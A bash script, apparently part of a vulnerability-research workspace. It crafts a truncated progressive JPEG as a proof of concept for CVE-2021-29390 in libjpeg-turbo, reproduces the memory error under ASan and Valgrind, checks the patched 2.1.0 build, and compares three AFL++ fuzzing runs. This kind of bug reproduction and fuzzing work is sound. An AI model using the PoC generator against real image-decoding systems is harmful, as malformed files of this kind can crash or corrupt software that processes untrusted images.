#!/usr/bin/env bash
set -u

mkdir -p /workspace/evidence/tv2 /workspace/seeds_baseline

echo "=== [1] GENERATE BASELINE SEED & CVE-2021-29390 POC ==="
python3 - <<'PY'
import subprocess, os

# 1. Create a 16x16 PPM image and encode as Baseline JPEG (no -progressive)
w, h = 16, 16
ppm = f"P6\n{w} {h}\n255\n".encode() + bytes([(i * 17) % 256 for i in range(w * h * 3)])
with open("/tmp/base16.ppm", "wb") as f:
    f.write(ppm)
subprocess.run([
    "/workspace/libjpeg-turbo-2.0.90/build-plain/cjpeg",
    "-outfile", "/workspace/seeds_baseline/baseline.jpg",
    "/tmp/base16.ppm"
], check=True)

# 2. Create a narrow 4x16 PPM and encode as Progressive JPEG, then truncate to DC-only scan
#    so decompress_smooth_data() is entered with width_in_blocks == 1 (last_block_column == 0)
w2, h2 = 4, 16
ppm2 = f"P6\n{w2} {h2}\n255\n".encode() + bytes([(i * 31) % 256 for i in range(w2 * h2 * 3)])
with open("/tmp/narrow4x16.ppm", "wb") as f:
    f.write(ppm2)
subprocess.run([
    "/workspace/libjpeg-turbo-2.0.90/build-plain/cjpeg",
    "-progressive", "-grayscale",
    "-outfile", "/tmp/narrow4x16_prog.jpg",
    "/tmp/narrow4x16.ppm"
], check=True)

data = open("/tmp/narrow4x16_prog.jpg", "rb").read()
# Find second SOS marker (0xFF 0xDA) and truncate right before it + append EOI (0xFF 0xD9)
first_sos = data.find(b"\xff\xda")
second_sos = data.find(b"\xff\xda", first_sos + 2)
if second_sos != -1:
    poc = data[:second_sos] + b"\xff\xd9"
else:
    poc = data[:-20] + b"\xff\xd9"

with open("/workspace/evidence/tv2/poc_cve_2021_29390.jpg", "wb") as f:
    f.write(poc)
print(f"Created baseline.jpg ({os.path.getsize('/workspace/seeds_baseline/baseline.jpg')} bytes)")
print(f"Created poc_cve_2021_29390.jpg ({len(poc)} bytes, first_sos={first_sos}, second_sos={second_sos})")
PY

echo ""
echo "=== [2] VERIFY CVE-2021-29390 ON 2.0.90 WITH ASAN (build-asan & build-afl) ==="
{
  echo "$ /workspace/libjpeg-turbo-2.0.90/build-asan/djpeg -debug -outfile /dev/null /workspace/evidence/tv2/poc_cve_2021_29390.jpg"
  ASAN_OPTIONS=detect_leaks=0 /workspace/libjpeg-turbo-2.0.90/build-asan/djpeg -debug -outfile /dev/null /workspace/evidence/tv2/poc_cve_2021_29390.jpg 2>&1
  echo "Exit code: $?"
} | tee /workspace/evidence/tv2/cve_2021_29390_asan_2.0.90.log

echo ""
echo "=== [3] VERIFY CVE-2021-29390 ON 2.0.90 WITH VALGRIND (build-plain, NO ASAN) ==="
{
  echo "$ valgrind --leak-check=yes --track-origins=yes /workspace/libjpeg-turbo-2.0.90/build-plain/djpeg -outfile /dev/null /workspace/evidence/tv2/poc_cve_2021_29390.jpg"
  valgrind --leak-check=yes --track-origins=yes /workspace/libjpeg-turbo-2.0.90/build-plain/djpeg -outfile /dev/null /workspace/evidence/tv2/poc_cve_2021_29390.jpg 2>&1
  echo "Exit code: $?"
} | tee /workspace/evidence/tv2/cve_2021_29390_valgrind_2.0.90.log

echo ""
echo "=== [4] VERIFY PATCHED 2.1.0 WITH ASAN ON SAME CVE-2021-29390 POC ==="
{
  echo "$ /workspace/libjpeg-turbo-2.1.0/build-asan/djpeg -debug -outfile /dev/null /workspace/evidence/tv2/poc_cve_2021_29390.jpg"
  ASAN_OPTIONS=detect_leaks=0 /workspace/libjpeg-turbo-2.1.0/build-asan/djpeg -debug -outfile /dev/null /workspace/evidence/tv2/poc_cve_2021_29390.jpg 2>&1
  echo "Exit code: $?"
} | tee /workspace/evidence/tv2/cve_2021_29390_patched_2.1.0.log

echo ""
echo "=== [5] RUN 3-WAY AFL++ COMPARISON (WITH ASAN-ENABLED build-afl/djpeg, 60s EACH) ==="
export AFL_I_DONT_CARE_ABOUT_MISSING_CRASHES=1
export AFL_SKIP_CPUFREQ=1
export AFL_TMPDIR=/tmp
export ASAN_OPTIONS="abort_on_error=1:symbolize=0:detect_leaks=0"

# Scenario A: Baseline JPEG seed only (no dict)
rm -rf /workspace/evidence/tv2/afl_exp_baseline /tmp/.cur_input
echo "--- Scenario A: Baseline JPEG seed only (60s) ---"
afl-fuzz -V 60 -m none -t 1000 \
  -i /workspace/seeds_baseline \
  -o /workspace/evidence/tv2/afl_exp_baseline \
  -- /workspace/libjpeg-turbo-2.0.90/build-afl/djpeg -outfile /dev/null @@ >/workspace/evidence/tv2/afl_exp_baseline_run.log 2>&1 || true

# Scenario B: Progressive JPEG seeds only (no dict)
rm -rf /workspace/evidence/tv2/afl_exp_progressive /tmp/.cur_input
echo "--- Scenario B: Progressive JPEG seeds only (60s) ---"
afl-fuzz -V 60 -m none -t 1000 \
  -i /workspace/seeds_jpeg \
  -o /workspace/evidence/tv2/afl_exp_progressive \
  -- /workspace/libjpeg-turbo-2.0.90/build-afl/djpeg -outfile /dev/null @@ >/workspace/evidence/tv2/afl_exp_progressive_run.log 2>&1 || true

# Scenario C: Progressive JPEG seeds + jpeg.dict
rm -rf /workspace/evidence/tv2/afl_exp_prog_dict /tmp/.cur_input
echo "--- Scenario C: Progressive JPEG seeds + jpeg.dict (60s) ---"
afl-fuzz -V 60 -m none -t 1000 \
  -i /workspace/seeds_jpeg \
  -o /workspace/evidence/tv2/afl_exp_prog_dict \
  -x /workspace/jpeg.dict \
  -- /workspace/libjpeg-turbo-2.0.90/build-afl/djpeg -outfile /dev/null @@ >/workspace/evidence/tv2/afl_exp_prog_dict_run.log 2>&1 || true

echo ""
echo "=== [6] SUMMARY OF 3 AFL++ SCENARIOS ==="
for name in afl_exp_baseline afl_exp_progressive afl_exp_prog_dict; do
  echo "--- ${name} ---"
  if [ -f "/workspace/evidence/tv2/${name}/default/fuzzer_stats" ]; then
    grep -E "^(run_time|execs_done|execs_per_sec|corpus_count|edges_found|total_edges|bitmap_cvg|saved_crashes|saved_hangs|stability)" "/workspace/evidence/tv2/${name}/default/fuzzer_stats"
  else
    echo "NO fuzzer_stats found!"
    tail -n 15 "/workspace/evidence/tv2/${name}_run.log"
  fi
done | tee /workspace/evidence/tv2/afl_comparison_summary.log
